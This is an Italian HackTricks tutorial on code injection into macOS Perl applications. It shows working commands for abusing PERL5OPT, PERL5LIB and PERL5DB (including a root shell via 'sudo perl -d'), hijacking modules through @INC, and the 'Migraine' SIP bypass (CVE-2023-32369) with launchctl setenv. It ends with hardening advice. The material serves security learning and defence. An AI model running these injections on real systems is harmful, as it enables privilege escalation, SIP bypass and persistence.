# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Iniezione nelle applicazioni Perl di macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Tramite le variabili d’ambiente `PERL5OPT` e `PERL5LIB`

Usando la variabile d’ambiente **`PERL5OPT`** è possibile fare in modo che **Perl** esegua comandi arbitrari all’avvio dell’interprete (persino **prima** che venga analizzata la prima riga dello script di destinazione).  
Ad esempio, crea questo script:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Ora **esporta la variabile d’ambiente** ed esegui lo script **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Un’altra opzione consiste nel creare un modulo Perl (ad es. `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Quindi usa le variabili d’ambiente affinché il modulo venga trovato e caricato automaticamente:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Altre variabili d’ambiente interessanti

- **`PERL5DB`** – quando l’interprete viene avviato con il flag **`-d`** (debugger), il contenuto di `PERL5DB` viene eseguito come codice Perl *all’interno* del contesto del debugger.  
  Se puoi influenzare sia l’ambiente **sia** i flag della riga di comando di un processo Perl privilegiato, puoi fare qualcosa del genere:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – su Windows questa variabile controlla quale eseguibile della shell Perl utilizza quando deve avviare una shell. È menzionata qui solo per completezza, poiché non è rilevante su macOS.

Anche se `PERL5DB` richiede l’opzione `-d`, è comune trovare script di manutenzione o installazione eseguiti come *root* con questo flag abilitato per una diagnostica dettagliata, rendendo la variabile un valido vettore di escalation dei privilegi.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Tramite le dipendenze (abuso di @INC)

È possibile elencare i percorsi di inclusione in cui Perl effettuerà la ricerca (**`@INC`**) eseguendo:

```bash
perl -e 'print join("\n", @INC)'
```

Un tipico output su macOS 13/14 è simile al seguente:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Alcune delle cartelle restituite non esistono nemmeno; tuttavia **`/Library/Perl/5.30`** esiste, *non* è protetta da SIP e si trova *prima* delle cartelle protette da SIP. Pertanto, se puoi scrivere come *root* , puoi depositare un modulo malevolo (ad es. `File/Basename.pm`) che verrà caricato *in via preferenziale* da qualsiasi script privilegiato che importi quel modulo.

> [!WARNING]
> Per scrivere in `/Library/Perl` serve comunque **root** e macOS mostrerà una richiesta di **TCC** che domanda *l’accesso completo al disco* per il processo che esegue l’operazione di scrittura.

Ad esempio, se uno script importa **`use File::Basename;`** , sarebbe possibile creare `/Library/Perl/5.30/File/Basename.pm` contenente codice controllato dall’attaccante.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Elusione di SIP tramite Assistente Migrazione (CVE-2023-32369 “Migraine”)

Nel maggio 2023 Microsoft ha divulgato **CVE-2023-32369**, soprannominata **Migraine**, una tecnica post-sfruttamento che consente a un attaccante *root* di **eludere completamente la System Integrity Protection (SIP)**.  
Il componente vulnerabile è **`systemmigrationd`**, un daemon dotato del diritto **`com.apple.rootless.install.heritable`**. Ogni processo figlio avviato da questo daemon eredita il diritto e quindi viene eseguito **al di fuori** delle restrizioni di SIP.<sup>[[1]](#references)</sup>

Tra i processi figli individuati dai ricercatori c’è l’interprete firmato da Apple:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Poiché Perl rispetta `PERL5OPT` (e Bash rispetta `BASH_ENV`), è sufficiente avvelenare l’*ambiente* del daemon per ottenere l’esecuzione di codice arbitrario in un contesto privo di SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Quando viene eseguito `migrateLocalKDC`, `/usr/bin/perl` si avvia con il valore malevolo di `PERL5OPT` ed esegue `/private/tmp/migraine.sh` *prima che SIP venga riattivato*. Da quello script puoi, per esempio, copiare un payload all’interno di **`/System/Library/LaunchDaemons`** oppure assegnare l’attributo esteso `com.apple.rootless` per rendere un file **impossibile da eliminare**.

Apple ha risolto il problema in macOS **Ventura 13.4**, **Monterey 12.6.6** e **Big Sur 11.7.7**, ma i sistemi più vecchi o non aggiornati restano vulnerabili.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Raccomandazioni per rafforzare la sicurezza

1. **Elimina le variabili pericolose** – i launchdaemon o i processi cron con privilegi elevati dovrebbero avviarsi con un ambiente pulito (`launchctl unsetenv PERL5OPT`, `env -i` e così via).
2. **Evita di eseguire interpreti come root** , a meno che non sia strettamente necessario. Usa binari compilati o rimuovi i privilegi il prima possibile.
3. **Avvia gli script del fornitore con `-T` (modalità taint)** affinché Perl ignori `PERL5OPT` e altre opzioni non sicure quando è attivo il controllo taint.
4. **Mantieni macOS aggiornato** – “Migraine” è stata completamente corretta nelle versioni attuali.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Blog sulla sicurezza di Microsoft – Nuova vulnerabilità di macOS: Migraine potrebbe aggirare la protezione dell’integrità del sistema (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: Parte 1 - Aggiramento di SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
